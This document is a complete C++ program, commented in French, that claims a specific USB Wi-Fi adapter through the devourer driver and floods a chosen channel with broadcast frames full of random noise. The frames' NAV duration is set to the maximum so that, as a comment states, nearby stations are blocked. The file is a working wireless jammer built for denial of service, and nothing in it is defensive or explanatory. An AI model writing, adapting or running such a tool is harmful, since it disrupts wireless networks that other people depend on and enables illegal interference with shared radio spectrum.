/*
g++ -O3 -std=c++20 jammer.cpp ../devourer/build/libdevourer.a -I../devourer/src -I../devourer/hal $(pkg-config --cflags --libs libusb-1.0) -lpthread -o jammer

jammer <canal> [mcs] [delai_us]

./jammer 149 0 500

*/
#include <array>
#include <atomic>
#include <chrono>
#include <csignal>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <memory>
#include <random>
#include <thread>
#include <libusb-1.0/libusb.h>
#include "WiFiDriver.h"

std::atomic<bool> g_run{true};

#pragma pack(push, 1)
struct Rtap {
    uint8_t ver = 0, pad = 0;
    uint16_t len = 12;
    uint32_t pres = (1u << 19);
    uint8_t known = 7, flags = 0, mcs = 0, pad2 = 0;
};
struct Dot11 {
    uint16_t fc = 0x0008, dur = 0x7FFF; // NAV duration max pour bloquer les voisins
    uint8_t a1[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    uint8_t a2[6] = {0xDE, 0xAD, 0xBE, 0xEF, 0x00, 0x01};
    uint8_t a3[6] = {0xDE, 0xAD, 0xBE, 0xEF, 0x00, 0x02};
    uint16_t seq = 0;
};
#pragma pack(pop)

int main(int argc, char** argv) {
    auto stop = [](int) { g_run = false; };
    std::signal(SIGINT, stop);
    std::signal(SIGTERM, stop);

    uint8_t ch = (argc > 1) ? static_cast<uint8_t>(std::atoi(argv[1])) : 149;
    uint8_t mcs = (argc > 2) ? static_cast<uint8_t>(std::atoi(argv[2])) : 0;
    int delay_us = (argc > 3) ? std::atoi(argv[3]) : 500;

    libusb_context* ctx = nullptr;
    libusb_init(&ctx);
    libusb_device** list = nullptr;
    ssize_t n = libusb_get_device_list(ctx, &list);
    libusb_device_handle* h = nullptr;

    for (ssize_t i = 0; i < n; ++i) {
        libusb_device_descriptor d{};
        if (!libusb_get_device_descriptor(list[i], &d) && d.idVendor == 0x0b05 && d.idProduct == 0x17d2 && !libusb_open(list[i], &h)) {
            libusb_set_auto_detach_kernel_driver(h, 1);
            if (!libusb_claim_interface(h, 0)) break;
            libusb_close(h);
            h = nullptr;
        }
    }
    libusb_free_device_list(list, 1);
    if (!h) {
        std::fprintf(stderr, "Erreur: adaptateur 0b05:17d2 introuvable ou occupé.\n");
        return 1;
    }

    auto log = std::make_shared<Logger>();
    log->set_level(Logger::Level::Warn);
    WiFiDriver drv(log);
    auto radio = drv.CreateRadio(h, ctx);
    if (!radio) return 1;

    radio->InitWrite(SelectedChannel{ch, 0, CHANNEL_WIDTH_20});
    // Calibration RF (basculement 2.4G -> canal cible)
    radio->FastRetune(ch == 6 ? 1 : 6, true);
    std::this_thread::sleep_for(std::chrono::milliseconds(100));
    radio->FastRetune(ch, true);
    std::this_thread::sleep_for(std::chrono::milliseconds(100));

    // Préparation d'une trame de 1400 octets remplie de bruit aléatoire
    alignas(64) std::array<uint8_t, sizeof(Rtap) + sizeof(Dot11) + 1400> pkt{};
    Rtap r;
    r.mcs = mcs;
    Dot11 hdr;
    std::memcpy(pkt.data(), &r, sizeof(r));
    std::memcpy(pkt.data() + sizeof(r), &hdr, sizeof(hdr));

    std::mt19937 rng(42);
    for (size_t i = sizeof(r) + sizeof(hdr); i < pkt.size(); ++i) {
        pkt[i] = static_cast<uint8_t>(rng() & 0xFF);
    }

    std::fprintf(stderr, "[NOISE] Injection continue sur ch=%u (MCS=%u, delay=%d us)... Ctrl+C pour stopper.\n", ch, mcs, delay_us);

    uint64_t sent = 0;
    auto t0 = std::chrono::steady_clock::now();

    while (g_run) {
        radio->send_packet(pkt.data(), pkt.size());
        sent++;

        if (delay_us > 0) {
            std::this_thread::sleep_for(std::chrono::microseconds(delay_us));
        }

        if (sent % 1000 == 0) {
            auto now = std::chrono::steady_clock::now();
            if (std::chrono::duration_cast<std::chrono::seconds>(now - t0).count() >= 1) {
                std::fprintf(stderr, "[NOISE] ch=%u | %lu paquets envoyés (~%.1f Mbps)\n",
                             ch, sent, (sent * pkt.size() * 8.0) / 1e6);
                sent = 0;
                t0 = now;
            }
        }
    }

    radio.reset();
    libusb_release_interface(h, 0);
    libusb_close(h);
    libusb_exit(ctx);
    return 0;
}

